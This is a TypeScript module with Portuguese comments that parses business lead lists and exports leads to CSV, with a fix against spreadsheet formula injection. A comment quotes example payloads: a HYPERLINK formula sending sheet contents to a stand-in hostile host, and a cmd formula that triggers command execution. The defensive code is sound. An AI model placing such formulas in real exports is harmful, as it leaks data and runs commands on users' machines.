import { normalizarUsername } from "./instagram";
import { MOTIVO_LABEL, detectarMotivo } from "./motivo";
import { CANAL_LABEL, STATUS_LABEL } from "./tipos";
import type { Lead, Negocio } from "./tipos";
import { normalizarTelefone } from "./whatsapp";

/// Aceita o que sai de planilha, do bloco de notas ou de uma lista levantada
/// à mão. Uma linha por negócio:
///   Nome | Telefone | Site | @instagram
/// Site e @ são opcionais. Separador pode ser `|`, tabulação ou vírgula.
export function parsearLista(
  texto: string,
  categoria: string,
  cidade: string,
  uf: string,
): Negocio[] {
  const linhas = texto
    .split("\n")
    .map((l) => l.trim())
    .filter(Boolean);

  const negocios: Negocio[] = [];

  for (const [i, linha] of linhas.entries()) {
    const separador = linha.includes("|")
      ? "|"
      : linha.includes("\t")
        ? "\t"
        : ",";
    const colunas = linha.split(separador).map((c) => c.trim());

    const nome = colunas[0];
    if (!nome) continue;
    // Pula um provável cabeçalho de planilha.
    if (i === 0 && /^nome$/i.test(nome)) continue;

    const telefone =
      colunas[1] && normalizarTelefone(colunas[1]) ? colunas[1] : null;
    const site = colunas[2]?.replace(/^["']|["']$/g, "") || null;
    const instagram = colunas[3] ? normalizarUsername(colunas[3]) : null;

    negocios.push({
      placeId: `manual-${slug(nome)}-${i}`,
      nome,
      endereco: `${cidade}, ${uf}`,
      cidade,
      uf,
      telefone,
      site,
      instagram,
      email: null,
      nota: null,
      totalAvaliacoes: null,
      categoria,
    });
  }

  return negocios;
}

function slug(texto: string): string {
  return texto
    .toLowerCase()
    .normalize("NFD")
    .replace(/\p{Diacritic}/gu, "")
    .replace(/[^a-z0-9]+/g, "-")
    .slice(0, 40);
}

/// ══════════════════════════════════════════════════════════════
///  O NOME DA EMPRESA PODE SER UMA FÓRMULA DE PLANILHA
/// ══════════════════════════════════════════════════════════════
///
///  Encontrado na auditoria de 2026-09-01. O nome do lead vem do
///  OpenStreetMap, que qualquer pessoa do mundo edita. Uma célula que
///  começa com `=`, `+`, `-`, `@`, tabulação ou retorno de carro é lida
///  como FÓRMULA pelo Excel e pelo LibreOffice no instante em que o
///  arquivo é aberto.
///
///  Não é teoria: `=HYPERLINK("http://sitehostil/?"&A1,"clique")` manda o
///  conteúdo da planilha para fora quando alguém clica, e a família
///  `=cmd|'/c ...'!A1` chega a pedir execução de comando. Escapar aspas,
///  que era tudo o que esta função fazia, não protege disso: o problema
///  não é quebrar o CSV, é o que a planilha faz depois de lê-lo.
///
///  A defesa aceita é prefixar um apóstrofo, que a planilha entende como
///  "isto é texto" e não mostra na célula. O arquivo continua legível em
///  qualquer editor de texto.
function celula(valor: string | number | null | undefined): string {
  const texto = valor === null || valor === undefined ? "" : String(valor);
  const perigoso = /^[=+\-@\t\r]/.test(texto);
  const seguro = perigoso ? `'${texto}` : texto;
  return `"${seguro.replace(/"/g, '""')}"`;
}

export function paraCSV(leads: Lead[]): string {
  const cabecalho = [
    "Nome",
    "Segmento",
    "Cidade",
    "UF",
    "Telefone",
    "Status WhatsApp",
    "Instagram",
    "Status Instagram",
    "Site",
    "Problema",
    "Tempo (s)",
    "Nota",
    "Avaliacoes",
    "Endereco",
  ];

  const linhas = leads.map((lead) => {
    const motivo = detectarMotivo(lead.negocio, lead.diagnostico);
    const ms = lead.diagnostico?.tempoCarregamentoMs;
    const wpp = lead.canais.whatsapp;
    const ig = lead.canais.instagram;

    return [
      celula(lead.negocio.nome),
      celula(lead.negocio.categoria),
      celula(lead.negocio.cidade),
      celula(lead.negocio.uf),
      celula(wpp?.numero ?? lead.negocio.telefone),
      celula(wpp ? STATUS_LABEL[wpp.status] : "sem canal"),
      celula(ig ? `@${ig.username}` : ""),
      celula(ig ? STATUS_LABEL[ig.status] : "sem canal"),
      celula(lead.negocio.site),
      celula(MOTIVO_LABEL[motivo]),
      celula(ms != null ? (ms / 1000).toFixed(1) : ""),
      celula(lead.negocio.nota),
      celula(lead.negocio.totalAvaliacoes),
      celula(lead.negocio.endereco),
    ].join(",");
  });

  // BOM para o Excel abrir os acentos corretamente.
  return "﻿" + [cabecalho.map(celula).join(","), ...linhas].join("\r\n");
}

export function historicoParaCSV(
  registros: {
    leadNome: string;
    canal: keyof typeof CANAL_LABEL;
    status: string;
    em: string;
  }[],
): string {
  const cabecalho = ["Lead", "Canal", "Status", "Data"];
  const linhas = registros.map((r) =>
    [
      celula(r.leadNome),
      celula(CANAL_LABEL[r.canal]),
      celula(r.status),
      celula(new Date(r.em).toLocaleString("pt-BR")),
    ].join(","),
  );
  return "﻿" + [cabecalho.map(celula).join(","), ...linhas].join("\r\n");
}
